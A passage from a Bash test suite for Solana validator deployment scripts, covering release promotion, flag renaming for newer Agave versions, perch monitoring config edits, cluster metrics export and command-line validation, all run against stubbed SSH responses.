  out="$(STUB_RESPONSES=$F/host-hexis.responses ascend promote --host 1.2.3.4 --ssh-key "$WORK/key" --release nope)"

  it "promote rejects a release that is not staged"
  assert_contains "$out" "No such staged release: nope"

  out="$(STUB_RESPONSES=$F/host-hexis.responses ascend promote --host 1.2.3.4 --ssh-key "$WORK/key" \
        --release 'v4.2.2+concorde.1' --min-idle-time 20 --skip-new-snapshot-check)"

  it "--skip-new-snapshot-check reaches the exit command"
  assert_contains "$out" "exit --min-idle-time 20 --max-delinquent-stake 5 --skip-new-snapshot-check"

  # After the flip the symlink points at the new build, so an admin-RPC call
  # through it would cross a version boundary against the running process.
  it "promote issues exit via the release that is still running"
  assert_contains "$out" "/home/sol/hexis/releases/4.2.1/agave-validator --ledger /mnt/ledger exit"

  out="$(STUB_RESPONSES=$F/host-hexis.responses ascend promote --host 1.2.3.4 --ssh-key "$WORK/key" \
        --release 'v4.2.2+concorde.1')"

  it "restart defaults to min-idle-time 20, max-delinquent-stake 5, skipping the snapshot wait"
  assert_contains "$out" "exit --min-idle-time 20 --max-delinquent-stake 5 --skip-new-snapshot-check"

  out="$(STUB_RESPONSES=$F/host-hexis.responses ascend promote --host 1.2.3.4 --ssh-key "$WORK/key" \
        --release 'v4.2.2+concorde.1' --wait-for-new-snapshot)"

  it "--wait-for-new-snapshot drops --skip-new-snapshot-check"
  assert_not_contains "$out" "--skip-new-snapshot-check"

  it "promote leaves a current arb-enable.sh alone"
  assert_not_contains "$out" "Regenerating"

  # An arb-enable.sh from before the --program-size guard aborts on 4.3.2+concorde.1+
  printf '%s\n' "*then echo missing*|stale" > "$WORK/stale-arb-enable.responses"
  cat "$F/host-hexis.responses" >> "$WORK/stale-arb-enable.responses"
  out="$(STUB_RESPONSES=$WORK/stale-arb-enable.responses ascend promote --host 1.2.3.4 --ssh-key "$WORK/key" \
        --release 'v4.2.2+concorde.1')"

  it "promote regenerates an arb-enable.sh with an unguarded --program-size"
  assert_contains "$out" "Regenerating /home/sol/hexis/arb-enable.sh"

  out="$(STUB_RESPONSES=$WORK/stale-arb-enable.responses ascend upgrade --host 1.2.3.4 --ssh-key "$WORK/key" \
        --hexis-binary "$WORK/binary" --dry-run)"

  it "upgrade regenerates an arb-enable.sh with an unguarded --program-size"
  assert_contains "$out" "Regenerating /home/sol/hexis/arb-enable.sh"
fi

# === XDP / PoH flag rename (Agave 4.3+) ====================================
if should_run "xdp"; then
group "XDP / PoH flag rename"
  F="$ROOT/test/fixtures"
  source "${ROOT}/lib/hexis.sh"

  old_flags='    --experimental-retransmit-xdp-cpu-cores 1 \
    --experimental-poh-pinned-cpu-core 10 \
    --experimental-retransmit-xdp-interface enp1s0f0 \
    --experimental-retransmit-xdp-zero-copy \'
  renamed="$(sed "$(xdp_rename_sed)" <<< "$old_flags")"

  it "renames every --experimental-* XDP/PoH flag"
  assert_eq "$renamed" '    --xdp-cpu-cores 1 \
    --poh-pinned-cpu-core 10 \
    --xdp-interface enp1s0f0 \
    --xdp-zero-copy \'

  it "the old-flag pattern finds nothing after the rename"
  assert_eq "$(grep -cE -- "$XDP_OLD_FLAGS_RE" <<< "$renamed")" "0"

  # Host responses: validator.sh carries the old names; the binary's answers vary
  old_xdp="*grep -cE -- '--experimental*|4"
  new_ok="*agave-validator --xdp-cpu-cores 1 --version*|yes"
  new_rejected="*agave-validator --xdp-cpu-cores 1 --version*|no"
  old_rejected="*agave-validator --experimental-retransmit-xdp-cpu-cores 1 --version*|no"
  # sol_script streams its script over stdin, so the call is "sol@host bash -s"
  diff_back="*sol@1.2.3.4 bash -s|--- /home/sol/validator.sh"

  printf '%s\n' "$old_xdp" "$new_ok" "$diff_back" > "$WORK/xdp-new.responses"
  cat "$F/host-hexis.responses" >> "$WORK/xdp-new.responses"
  out="$(STUB_RESPONSES=$WORK/xdp-new.responses ascend promote --host 1.2.3.4 --ssh-key "$WORK/key" \
        --release 'v4.2.2+concorde.1' --yes --restart)"

  it "promote renames the flags when the new release takes the current names"
  assert_contains "$out" "uses the current XDP/PoH flag names — renaming them in /home/sol/validator.sh"

  it "promote still restarts after a successful rename"
  assert_contains "$out" "Exiting the validator gracefully"

  out="$(STUB_RESPONSES=$WORK/xdp-new.responses ascend promote --host 1.2.3.4 --ssh-key "$WORK/key" \
        --release 'v4.2.2+concorde.1' --yes --restart --dry-run)"

  it "a restart tells perch first, once the restart window is open, on a host that runs it"
  assert_contains "$out" "if [ -x /home/sol/perch/maint ]; then /home/sol/hexis/releases/"
  assert_contains "$out" "wait-for-restart-window --min-idle-time 20 --max-delinquent-stake 5 --skip-new-snapshot-check && if [ -x /home/sol/perch/maint ]; then /home/sol/perch/maint restart 1h"

  # Run the generated perch lines against a scratch config; ss is a stub that
  # reports the ports named in SS_PORTS as listening
  pc_dir="$(mktemp -d)"; mkdir "$pc_dir/bin"
  printf '#!/bin/sh\nfor p in $SS_PORTS; do echo "LISTEN 0 128 127.0.0.1:$p 0.0.0.0:*"; done\n' > "$pc_dir/bin/ss"
  printf '#!/bin/sh\nexit 0\n' > "$pc_dir/bin/systemctl"
  chmod +x "$pc_dir/bin/ss" "$pc_dir/bin/systemctl"
  pc_write() {
    printf '%s\n' '[watchtower]' 'name = "x"' '' '# Its own RPC' '[[endpoints]]' 'name = "localhost"' \
      'url = "http://127.0.0.1:8899"' 'monitor = true' '' '[[endpoints]]' 'name = "public"' \
      'url = "https://rpc.example"' '' '[quorum]' 'min_definite = 2' > "$pc_dir/config.toml"
  }
  pc_run() { ( PATH="$pc_dir/bin:$PATH"; eval "$("$1" sol | sed "1s|.*|perch_cfg=\"$pc_dir/config.toml\"|")" ); }

  pc_write
  SS_PORTS="" pc_run perch_local_rpc_off_cmd >/dev/null
  it "after a move to Firedancer, perch stops watching the RPC port that is gone"
  assert_not_contains "$(cat "$pc_dir/config.toml")" "127.0.0.1:8899"

  it "and keeps its other endpoints and settings"
  assert_contains "$(cat "$pc_dir/config.toml")" 'url = "https://rpc.example"'
  assert_contains "$(cat "$pc_dir/config.toml")" 'min_definite = 2'

  it "and keeps the config it had, for the way back"
  assert_contains "$(cat "$pc_dir/config.toml.bak-pre-firedancer")" "127.0.0.1:8899"

  pc_run perch_local_rpc_on_cmd >/dev/null
  it "a rollback puts perch's config back"
  assert_contains "$(cat "$pc_dir/config.toml")" "127.0.0.1:8899"

  pc_write
  SS_PORTS="8899" pc_run perch_local_rpc_off_cmd >/dev/null
  it "perch keeps the local endpoint when Firedancer does serve RPC there"
  assert_contains "$(cat "$pc_dir/config.toml")" "127.0.0.1:8899"

  pc_write
  it "a dead local RPC endpoint in perch is noticed"
  assert_eq "$(SS_PORTS="" pc_run perch_local_rpc_dead_cmd)" "yes"

  it "but not while something listens there"
  assert_eq "$(SS_PORTS="8899" pc_run perch_local_rpc_dead_cmd)" "no"

  printf '%s\n' '[[endpoints]]' 'name = "public"' 'url = "https://rpc.example"' '' '[[hosts]]' 'url = "http://127.0.0.1:9100/metrics"' > "$pc_dir/config.toml"
  it "and node_exporter on a local address is not taken for the validator's RPC"
  assert_eq "$(SS_PORTS="" pc_run perch_local_rpc_dead_cmd)" "no"

  printf '%s\n' '[[endpoints]]' 'name = "localhost"' 'url = "http://127.0.0.1:8899"' > "$pc_dir/config.toml"
  it "perch's only endpoint is not taken away, and the script says so"
  assert_contains "$(SS_PORTS="" pc_run perch_local_rpc_off_cmd)" "its only endpoint is this host's own RPC"
  assert_contains "$(cat "$pc_dir/config.toml")" "127.0.0.1:8899"

  # --- perch installed system-wide, as the current arise.sh does it ---
  it "from root, the restart is declared to a perch in the user's home or a system-wide one"
  assert_contains "$(perch_maint_cmd sol 2h root)" 'elif command -v perch >/dev/null 2>&1 && [ -f /etc/perch/config.toml ]; then perch --config /etc/perch/config.toml maint restart 2h'

  printf '#!/bin/sh\necho "$@" >> "%s/perch.calls"\n' "$pc_dir" > "$pc_dir/bin/perch"; chmod +x "$pc_dir/bin/perch"
  ( PERCH_SYSTEM_CFG="$pc_dir/system.toml"; touch "$PERCH_SYSTEM_CFG"; PATH="$pc_dir/bin:$PATH"; eval "$(perch_maint_cmd nobody-here 2h root)" )
  it "a system-wide perch is told through its own command"
  assert_eq "$(cat "$pc_dir/perch.calls" 2>/dev/null)" "--config $pc_dir/system.toml maint restart 2h"

  rm -f "$pc_dir/perch.calls"
  ( PERCH_SYSTEM_CFG="$pc_dir/none.toml"; PATH="$pc_dir/bin:$PATH"; eval "$(perch_maint_cmd nobody-here 2h root)" )
  it "a host with no perch config is left alone"
  assert_file_missing "$pc_dir/perch.calls"

  it "the validator user's own text never reaches for the system-wide perch"
  assert_not_contains "$(perch_maint_cmd sol 1h)" "/etc/perch"

  it "the config helpers fall back to the system-wide config when the home has none"
  # shellcheck disable=SC2154  # perch_cfg is set by the line being evaluated
  assert_eq "$(PERCH_SYSTEM_CFG="$pc_dir/system.toml"; eval "$(perch_cfg_line nobody-here)"; echo "$perch_cfg")" "$pc_dir/system.toml"

  # the whole way there and back on a system-wide config: sc_run leaves line 1 alone
  sc_run() { ( PERCH_SYSTEM_CFG="$pc_dir/config.toml"; PATH="$pc_dir/bin:$PATH"; eval "$("$1" nobody-here)" ); }
  pc_write; chmod 640 "$pc_dir/config.toml"; rm -f "$pc_dir/config.toml.bak-pre-firedancer"
  SS_PORTS="" sc_run perch_local_rpc_off_cmd >/dev/null
  it "a system-wide perch loses the dead local endpoint too"
  assert_not_contains "$(cat "$pc_dir/config.toml")" "127.0.0.1:8899"
  assert_contains "$(cat "$pc_dir/config.toml.bak-pre-firedancer")" "127.0.0.1:8899"

  sc_run perch_local_rpc_on_cmd >/dev/null
  it "and gets it back on a rollback, with the file's mode unchanged"
  assert_contains "$(cat "$pc_dir/config.toml")" "127.0.0.1:8899"
  assert_eq "$(file_mode "$pc_dir/config.toml")" "640"
  assert_file_missing "$pc_dir/config.toml.bak-pre-firedancer"

  { printf '%s\n' '*command -v perch*|system'; cat "$WORK/xdp-new.responses"; } > "$WORK/perch-system.responses"
  out="$(STUB_RESPONSES=$WORK/perch-system.responses ascend promote --host 1.2.3.4 --ssh-key "$WORK/key" \
        --release 'v4.2.2+concorde.1' --yes --restart --dry-run)"
  it "ascend declares a restart to a system-wide perch through root, after the window"
  assert_order "$out" "wait-for-restart-window --min-idle-time 20" "perch --config /etc/perch/config.toml maint restart 1h"
  assert_contains "$out" "[DRY RUN] root script via monarch@1.2.3.4"

  # --- perch reading Firedancer's metrics -----------------------------------
  # A perch that answers --version with $PERCH_VER and turns down any config
  # holding the word in $PERCH_REJECT.
  cat > "$pc_dir/bin/perch" <<'FAKE'
#!/bin/sh
case "$*" in
  *--version*) echo "perch ${PERCH_VER} (abc1234)" ;;
  *--check-config*) [ -z "${PERCH_REJECT:-}" ] || ! grep -q "$PERCH_REJECT" "$2" ;;
esac
FAKE
  chmod +x "$pc_dir/bin/perch"
  printf '%s\n' '[layout]' '    net_tile_count = 1' '' '[tiles.metric]' '    prometheus_listen_address = "10.1.2.3"' \
    '    prometheus_listen_port = 7999' '' '[tiles.gui]' '    prometheus_listen_port = 1' > "$pc_dir/fd.toml"
  fd_url='firedancer_url = "http://10.1.2.3:7999/metrics"'
  pf_write() {
    printf '%s\n' '[[endpoints]]' 'name = "public"' 'url = "https://rpc.example"' '' \
      '[[hosts]]' 'name = "this-hw"' 'url = "http://127.0.0.1:9100/metrics"' 'mountpoints = ["/"]' '' \
      '[checks.cluster_stake]' 'enabled = false' > "$pc_dir/config.toml"
  }
  pf_on()  { ( PATH="$pc_dir/bin:$PATH"; eval "$(perch_firedancer_on_cmd nobody-here "${1:-$pc_dir/fd.toml}" | sed "1s|.*|perch_cfg=\"$pc_dir/config.toml\"|")" ); }
  pf_off() { ( PATH="$pc_dir/bin:$PATH"; eval "$(perch_firedancer_off_cmd nobody-here | sed "1s|.*|perch_cfg=\"$pc_dir/config.toml\"|")" ); }

  pf_write; chmod 640 "$pc_dir/config.toml"
  out="$(PERCH_VER=1.6.0 pf_on)"
  it "a perch new enough is pointed at the address Firedancer serves its metrics on"
  assert_contains "$out" "now reads Firedancer's metrics at http://10.1.2.3:7999/metrics"
  assert_eq "$(grep -c 'firedancer_url' "$pc_dir/config.toml")" "1"

  it "the line goes under the url of this machine's [[hosts]] entry"
  assert_eq "$(grep -A1 '^url = "http://127.0.0.1:9100/metrics"' "$pc_dir/config.toml" | tail -1)" "$fd_url"

  it "nothing else in the config changes, and it keeps its mode"
  assert_eq "$(grep -v 'firedancer_url' "$pc_dir/config.toml")" "$(pf_write; cat "$pc_dir/config.toml")"
  PERCH_VER=1.6.0 pf_on >/dev/null
  assert_eq "$(file_mode "$pc_dir/config.toml")" "640"
  assert_file_missing "$pc_dir/config.toml.new"

  out="$(PERCH_VER=1.6.0 pf_on)"
  it "running it again adds no second line"
  assert_contains "$out" "already reads Firedancer's metrics"
  assert_eq "$(grep -c 'firedancer_url' "$pc_dir/config.toml")" "1"

  out="$(pf_off)"
  it "going back to Agave takes the line out again"
  assert_contains "$out" "no longer reads Firedancer's metrics"
  assert_eq "$(cat "$pc_dir/config.toml")" "$(pf_write; cat "$pc_dir/config.toml")"

  it "and says nothing when there was no such line"
  assert_eq "$(pf_off)" ""

  pf_write
  out="$(PERCH_VER=1.5.4 pf_on)"
  it "an older perch, which would refuse the key, is left alone and the reason given"
  assert_contains "$out" "1.5.4 cannot read Firedancer's metrics"
  assert_contains "$out" "needs perch 1.6.0 or newer"
  assert_not_contains "$(cat "$pc_dir/config.toml")" "firedancer_url"

  out="$(PERCH_VER=1.10.2 pf_on)"
  it "versions are compared as versions: 1.10 is newer than 1.6"
  assert_contains "$(cat "$pc_dir/config.toml")" "$fd_url"

  pf_write
  out="$(PERCH_VER=1.6.0 PERCH_REJECT=firedancer_url pf_on)"
  it "a config perch itself turns down is not put in place"
  assert_contains "$out" "turned down the config"
  assert_not_contains "$(cat "$pc_dir/config.toml")" "firedancer_url"
  assert_file_missing "$pc_dir/config.toml.new"

  printf '%s\n' '[[hosts]]' 'name = "other"' 'url = "http://10.0.0.9:9100/metrics"' '' \
    '[[hosts]]' 'name = "this-hw"' 'url = "http://127.0.0.1:9100/metrics"' '' '[quorum]' 'url = "x"' > "$pc_dir/config.toml"
  PERCH_VER=1.6.0 pf_on >/dev/null
  it "with several hosts, the one on loopback is this machine"
  assert_eq "$(grep -B1 'firedancer_url' "$pc_dir/config.toml" | head -1)" 'url = "http://127.0.0.1:9100/metrics"'
  assert_eq "$(grep -c 'firedancer_url' "$pc_dir/config.toml")" "1"

  printf '%s\n' '[[hosts]]' 'url = "http://10.0.0.8:9100/metrics"' '' '[[hosts]]' 'url = "http://10.0.0.9:9100/metrics"' > "$pc_dir/config.toml"
  out="$(PERCH_VER=1.6.0 pf_on)"
  it "with several hosts and none on loopback, it does not guess"
  assert_contains "$out" "no [[hosts]] entry"
  assert_contains "$out" "$fd_url"
  assert_not_contains "$(cat "$pc_dir/config.toml")" "firedancer_url"

  printf '%s\n' '[[endpoints]]' 'url = "https://rpc.example"' > "$pc_dir/config.toml"
  out="$(PERCH_VER=1.6.0 pf_on)"
  it "a perch that watches no host is left alone, and told what is missing"
  assert_contains "$out" "has no [[hosts]] entry for this machine"
  assert_contains "$out" "$fd_url"
  assert_not_contains "$(cat "$pc_dir/config.toml")" "firedancer_url"
  assert_file_missing "$pc_dir/config.toml.new"

  pf_write
  printf '%s\n' '[tiles.metric]' '    prometheus_listen_address = "0.0.0.0"' > "$pc_dir/fd-any.toml"
  PERCH_VER=1.6.0 pf_on "$pc_dir/fd-any.toml" >/dev/null
  it "metrics served on every address are read over loopback, on the default port"
  assert_contains "$(cat "$pc_dir/config.toml")" 'firedancer_url = "http://127.0.0.1:7999/metrics"'

  PERCH_VER=1.6.0 pf_on >/dev/null
  it "a metrics address that changed replaces the old line"
  assert_eq "$(grep 'firedancer_url' "$pc_dir/config.toml")" "$fd_url"

  rm -f "$pc_dir/bin/perch"
  pf_write
  it "a host without perch hears nothing about it"
  assert_eq "$(PATH="$pc_dir/bin:/usr/bin:/bin"; eval "$(perch_firedancer_on_cmd nobody-here "$pc_dir/fd.toml" | sed "1s|.*|perch_cfg=\"$pc_dir/config.toml\"|")")" ""

  rm -rf "$pc_dir"

  it "perch not hearing about it never stops a restart"
  assert_contains "$(perch_maint_cmd sol 2h root)" 'runuser -u sol -- /home/sol/perch/maint restart 2h || echo "perch: could not declare the restart'

  printf '%s\n' "$old_xdp" "$new_rejected" > "$WORK/xdp-old.responses"
  cat "$F/host-hexis.responses" >> "$WORK/xdp-old.responses"
  out="$(STUB_RESPONSES=$WORK/xdp-old.responses ascend promote --host 1.2.3.4 --ssh-key "$WORK/key" \
        --release 'v4.2.2+concorde.1' --yes)"

  it "leaves the old names alone for a binary that predates the rename"
  assert_not_contains "$out" "renaming them"

  # The rewrite produces no diff (it failed remotely) and the binary rejects the old names
  printf '%s\n' "$old_xdp" "$new_ok" "$old_rejected" > "$WORK/xdp-broken.responses"
  cat "$F/host-hexis.responses" >> "$WORK/xdp-broken.responses"
  out="$(STUB_RESPONSES=$WORK/xdp-broken.responses ascend promote --host 1.2.3.4 --ssh-key "$WORK/key" \
        --release 'v4.2.2+concorde.1' --yes --restart)"

  it "says the validator will not start when the old names are left for a 4.4+ binary"
  assert_contains "$out" "the validator will not start until they are renamed"

  it "refuses --restart rather than bring up a validator that cannot parse its flags"
  assert_contains "$out" "Skipping --restart"

  it "does not issue exit when the flags are broken"
  assert_not_contains "$out" "Exiting the validator gracefully"

  out="$(STUB_RESPONSES=$WORK/xdp-new.responses ascend upgrade --host 1.2.3.4 --ssh-key "$WORK/key" \
        --hexis-binary "$WORK/binary" --dry-run)"

  it "upgrade --dry-run reports the pending rename"
  assert_contains "$out" "[DRY RUN] would rename the --experimental-* XDP/PoH flags"

  out="$(STUB_RESPONSES=$WORK/xdp-new.responses ascend upgrade --host 1.2.3.4 --ssh-key "$WORK/key" \
        --hexis-binary "$WORK/binary" --stage-only --dry-run)"

  it "upgrade --stage-only leaves validator.sh for promote to fix"
  assert_not_contains "$out" "would rename"
fi

# === cluster metrics (SFDP) =================================================
if should_run "metrics"; then
group "cluster metrics (SFDP)"
  F="$ROOT/test/fixtures"
  source "${ROOT}/lib/hexis.sh"

  out="$(STUB_RESPONSES=$F/host-fresh.responses arise "${arise_base[@]}" \
        --ssh-key "$WORK/key" --identity "$WORK/id.json")"

  it "arise exports SOLANA_METRICS_CONFIG on mainnet"
  assert_contains "$out" "export SOLANA_METRICS_CONFIG=\"$SFDP_METRICS_MAINNET\""

  out="$(STUB_RESPONSES=$F/host-fresh.responses arise --host 1.2.3.4 --vote-account 7Np41oeYqPefeNQEHSv1UDhYrehxin3NStELsSKCT4K2 \
        --network testnet --no-auto-disks --no-xdp --dry-run \
        --ssh-key "$WORK/key" --identity "$WORK/id.json")"

  it "arise exports the testnet metrics endpoint on testnet"
  assert_contains "$out" "export SOLANA_METRICS_CONFIG=\"$SFDP_METRICS_TESTNET\""

  out="$(STUB_RESPONSES=$F/host-fresh.responses arise "${arise_base[@]}" \
        --ssh-key "$WORK/key" --identity "$WORK/id.json" \
        --hexis --hexis-binary "$WORK/binary" --hexis-signer "$WORK/signer.json")"

  it "arise exports both the cluster and the arb metrics config"
  assert_contains "$out" "export SOLANA_METRICS_CONFIG_ARB="

  it "cluster metrics come before the arb ones"
  assert_eq "$(grep -c 'export SOLANA_METRICS_CONFIG=' <<<"$out")" "1"

  out="$(STUB_RESPONSES=$F/host-fresh.responses arise "${arise_base[@]}" \
        --ssh-key "$WORK/key" --identity "$WORK/id.json" --metrics-config "")"

  it "--metrics-config '' opts out"
  assert_not_contains "$out" "export SOLANA_METRICS_CONFIG="

  it "--metrics-config '' warns that SFDP wants them"
  assert_contains "$out" "will not publish cluster metrics"

  out="$(STUB_RESPONSES=$F/host-fresh.responses arise "${arise_base[@]}" \
        --ssh-key "$WORK/key" --identity "$WORK/id.json" --metrics-config "host=https://mine:8086,db=x")"

  it "--metrics-config overrides the default"
  assert_contains "$out" 'export SOLANA_METRICS_CONFIG="host=https://mine:8086,db=x"'

  # --- the migrate patcher ---
  patcher="$WORK/patcher.sh"
  sed -n "/^PATCHER=\$(cat <<'AWKEOF'\$/,/^AWKEOF\$/p" "$ROOT/ascend.sh" | sed '1d;$d' > "$patcher"
  export HEXIS_DIR=/home/sol/hexis METRICS='arb=1' SIGVERIFY=2 SFDP_METRICS="$SFDP_METRICS_MAINNET"

  cat > "$WORK/nometrics.sh" <<'EOF'
#!/bin/bash
PATH=/home/sol/.local/share/solana/install/releases/active_release/bin:/usr/bin
exec agave-validator \
    --identity /home/sol/identity.json \
    --ledger /mnt/ledger
EOF
  ( cd "$WORK" && VALIDATOR_SH=nometrics.sh bash "$patcher" >/dev/null 2>&1 )
  result="$(cat "$WORK/nometrics.sh.ascend-new" 2>/dev/null)"

  it "migrate adds SOLANA_METRICS_CONFIG when the validator has none"
  assert_contains "$result" "export SOLANA_METRICS_CONFIG=\"$SFDP_METRICS_MAINNET\""

  # An existing config is the operator's; replacing it could point a working
  # validator at the wrong cluster database.
  cat > "$WORK/hasmetrics.sh" <<'EOF'
#!/bin/bash
PATH=/home/sol/.local/share/solana/install/releases/active_release/bin:/usr/bin
export SOLANA_METRICS_CONFIG="host=https://metrics.solana.com:8086,db=mainnet-beta,u=someone_else,p=theirs"
exec agave-validator \
    --identity /home/sol/identity.json \
    --ledger /mnt/ledger
EOF
  ( cd "$WORK" && VALIDATOR_SH=hasmetrics.sh bash "$patcher" >/dev/null 2>&1 )
  result="$(cat "$WORK/hasmetrics.sh.ascend-new" 2>/dev/null)"

  it "migrate leaves an existing SOLANA_METRICS_CONFIG alone"
  assert_contains "$result" "u=someone_else,p=theirs"

  it "migrate does not add a second SOLANA_METRICS_CONFIG"
  assert_eq "$(grep -c 'export SOLANA_METRICS_CONFIG=' <<<"$result")" "1"

  it "migrate still adds the arb metrics config alongside it"
  assert_contains "$result" "export SOLANA_METRICS_CONFIG_ARB="

  # A host already running Hexis is skipped by the migrate patcher, so the SFDP
  # gap on an existing box has to be repairable on its own.
  out="$(STUB_RESPONSES=$F/host-no-metrics.responses ascend upgrade --host 1.2.3.4 \
        --ssh-key "$WORK/key" --hexis-binary "$WORK/binary")"

  it "ascend warns when the host publishes no cluster metrics"
  assert_contains "$out" "exports no SOLANA_METRICS_CONFIG"

  it "that warning names the flag that fixes it"
  assert_contains "$out" "--fix-metrics"

  out="$(STUB_RESPONSES=$F/host-no-metrics.responses ascend upgrade --host 1.2.3.4 \
        --ssh-key "$WORK/key" --hexis-binary "$WORK/binary" --fix-metrics --dry-run)"

  it "--fix-metrics offers to add the export"
  assert_contains "$out" "would add 'export SOLANA_METRICS_CONFIG=...'"

  out="$(STUB_RESPONSES=$F/host-hexis.responses ascend upgrade --host 1.2.3.4 \
        --ssh-key "$WORK/key" --hexis-binary "$WORK/binary" --fix-metrics)"

  it "--fix-metrics is a no-op when the host already has one"
  assert_contains "$out" "already exports SOLANA_METRICS_CONFIG — nothing to fix"

  it "--fix-metrics with an empty --metrics-config is rejected"
  assert_contains "$(STUB_RESPONSES=$F/host-no-metrics.responses ascend upgrade --host 1.2.3.4 \
    --ssh-key "$WORK/key" --hexis-binary "$WORK/binary" --fix-metrics --metrics-config "")" \
    "--fix-metrics needs a value"
fi

# === CLI validation =========================================================
if should_run "cli"; then
group "CLI validation"
  it "ascend requires a mode"
  assert_contains "$(ascend --host 1.2.3.4)" "must be 'upgrade', 'migrate' or 'promote'"

  it "ascend requires a binary source"
  assert_contains "$(ascend upgrade --host 1.2.3.4 --ssh-key "$WORK/key")" \
    "One of --hexis-tag or --hexis-binary is required"

  it "ascend rejects a loopback Control bind"
  assert_contains "$(ascend migrate --host 1.2.3.4 --ssh-key "$WORK/key" --hexis-binary "$WORK/binary" \
    --hexis-control-bind 127.0.0.1:18082)" "must not be loopback"

  it "ascend rejects a missing file"
  assert_contains "$(ascend upgrade --host 1.2.3.4 --ssh-key "$WORK/key" --hexis-binary /nope)" \
    "File not found: /nope"

  it "arise rejects --hexis on testnet"
  assert_contains "$(arise --host 1.2.3.4 --ssh-key "$WORK/key" --identity "$WORK/id.json" \
    --vote-account 7Np41oeYqPefeNQEHSv1UDhYrehxin3NStELsSKCT4K2 --network testnet --hexis)" "requires --network mainnet"

  it "arise requires --host"
  assert_contains "$(arise)" "--host is required"

  it "arise rejects an unknown flag"
  assert_contains "$(arise --nonsense)" "Unknown option"

  # A value flag given last used to die on "$2: unbound variable" under set -u
  for script in arise.sh ascend.sh reawaken.sh system.sh; do
    case "$script" in
      ascend.sh)   mode="upgrade" ;;
      reawaken.sh) mode="status" ;;
      *)           mode="" ;;
    esac
    it "$script names the flag that is missing its value"
    # shellcheck disable=SC2086
    out=$( (cd "$ROOT" && ./"$script" $mode --host) 2>&1 )
    assert_contains "$out" "--host requires a value"
    it "$script does not hit an unbound variable on a flag with no value"
    assert_not_contains "$out" "unbound variable"

    it "$script --help exits 0 and prints usage"
    out=$( (cd "$ROOT" && ./"$script" --help) 2>&1 ); rc=$?
    assert_eq "$rc" "0"
    it "$script --help shows the usage text"
    assert_contains "$out" "Usage:"
    it "$script exits 1 on an unknown flag"
    # shellcheck disable=SC2086
    (cd "$ROOT" && ./"$script" $mode --nonsense) >/dev/null 2>&1; rc=$?
    assert_eq "$rc" "1"
  done

  # Printed commands are copy-pasted against real hosts. Without IdentitiesOnly
  # the agent offers every loaded key and can trip the server's MaxAuthTries.
  it "printed ssh commands carry the key and IdentitiesOnly"
  assert_contains "$(STUB_RESPONSES=$ROOT/test/fixtures/host-hexis.responses ascend upgrade \
    --host 1.2.3.4 --ssh-key "$WORK/key" --hexis-binary "$WORK/binary")" \
    "ssh -o IdentitiesOnly=yes -i $WORK/key sol@1.2.3.4"

  # --root-user only creates the admin user. Step 12 turns root login off, so
  # root work after the bootstrap goes through the admin user + sudo, and never
  # through sol, which has no sudo at all.
  out="$(STUB_RESPONSES=$ROOT/test/fixtures/host-fresh.responses arise "${arise_base[@]}" \
    --ssh-key "$WORK/key" --identity "$WORK/id.json" --root-user root)"

  it "arise runs root scripts as the admin user even with --root-user"
  assert_contains "$out" "root script via monarch@1.2.3.4"

  it "arise never runs root scripts over the root login"
  assert_not_contains "$out" "root script via root@"

  it "arise never runs root scripts as sol"
  assert_not_contains "$out" "root script via sol@"

  it "--admin-user names the account that holds sudo"
  assert_contains "$(STUB_RESPONSES=$ROOT/test/fixtures/host-fresh.responses arise "${arise_base[@]}" \
    --ssh-key "$WORK/key" --identity "$WORK/id.json" --admin-user ops)" "root script via ops@1.2.3.4"

  it "ascend refuses to upgrade a host with no hexis install"
  assert_contains "$(STUB_RESPONSES=$ROOT/test/fixtures/host-jito.responses ascend upgrade \
    --host 1.2.3.4 --ssh-key "$WORK/key" --hexis-binary "$WORK/binary")" "has not been migrated yet"

  # The uploaded binary dies on the host: the reason has to reach the operator
  printf '%s\n' "*incoming --version 2>/dev/null*|" \
    "*incoming --version 2>&1*|Illegal instruction (core dumped)\nexit code 132" > "$WORK/badbin.responses"
  cat "$ROOT/test/fixtures/host-hexis.responses" >> "$WORK/badbin.responses"
  out="$(STUB_RESPONSES=$WORK/badbin.responses ascend upgrade \
    --host 1.2.3.4 --ssh-key "$WORK/key" --hexis-binary "$WORK/binary")"

  it "ascend stops when the uploaded binary does not run"
  assert_contains "$out" "does not run on this host — nothing has been changed"

  it "ascend shows what the host printed when the binary fails"
  assert_contains "$out" "host says: Illegal instruction (core dumped)"

  it "ascend shows the failing exit code"
  assert_contains "$out" "host says: exit code 132"

  it "ascend names the local file it uploaded"
  assert_contains "$out" "local file: $WORK/binary"

  # No answer at all — the connection went away mid-install
  printf '%s\n' "*incoming --version*|" > "$WORK/dropped.responses"
  cat "$ROOT/test/fixtures/host-hexis.responses" >> "$WORK/dropped.responses"
  out="$(STUB_RESPONSES=$WORK/dropped.responses ascend upgrade \
    --host 1.2.3.4 --ssh-key "$WORK/key" --hexis-binary "$WORK/binary")"

  it "ascend blames a dropped connection, not the binary, when the host says nothing"
  assert_contains "$out" "the SSH connection probably dropped"
fi

# === Firedancer: lib ========================================================
if should_run "firedancer"; then
group "lib/firedancer.sh"
  source "${ROOT}/lib/hexis.sh"
  source "${ROOT}/lib/firedancer.sh"
  source "${ROOT}/lib/remote.sh"

  vsh='#!/bin/bash
exec agave-validator \
    --identity /home/sol/identity.json \
    --identity-extra /nope \
    # --ledger /commented/out \
    --ledger /mnt/ledger \
    --known-validator AAA \
    --known-validator BBB \
    --shred-receiver-address 1.1.1.1:1,2.2.2.2:2\
    --only-known-rpc \
    --limit-ledger-size'

  it "reads a flag value"
  assert_eq "$(fd_vsh_flag "$vsh" "--identity")" "/home/sol/identity.json"

  it "skips commented-out flags"
  assert_eq "$(fd_vsh_flag "$vsh" "--ledger")" "/mnt/ledger"

  it "reads every value of a repeated flag"
  assert_eq "$(fd_vsh_flag_all "$vsh" "--known-validator" | paste -sd, -)" "AAA,BBB"

  it "stops a value at a line continuation with no space before it"
  assert_eq "$(fd_vsh_flag "$vsh" "--shred-receiver-address")" "1.1.1.1:1,2.2.2.2:2"

  it "returns nothing for a flag that is absent"
  assert_eq "$(fd_vsh_flag "$vsh" "--block-engine-url")" ""

  it "detects plain Agave"
  assert_eq "$(fd_detect_source "$vsh")" "agave"

  it "detects Jito"
  assert_eq "$(fd_detect_source "$vsh
    --block-engine-url https://x \\")" "jito"

  it "detects Hexis Agave ahead of Jito"
  assert_eq "$(fd_detect_source "$vsh
    --block-engine-url https://x \\
    --arb-config /home/sol/hexis/arb-config.toml \\")" "hexis"

  it "picks the zen5 build for AMD family 26"
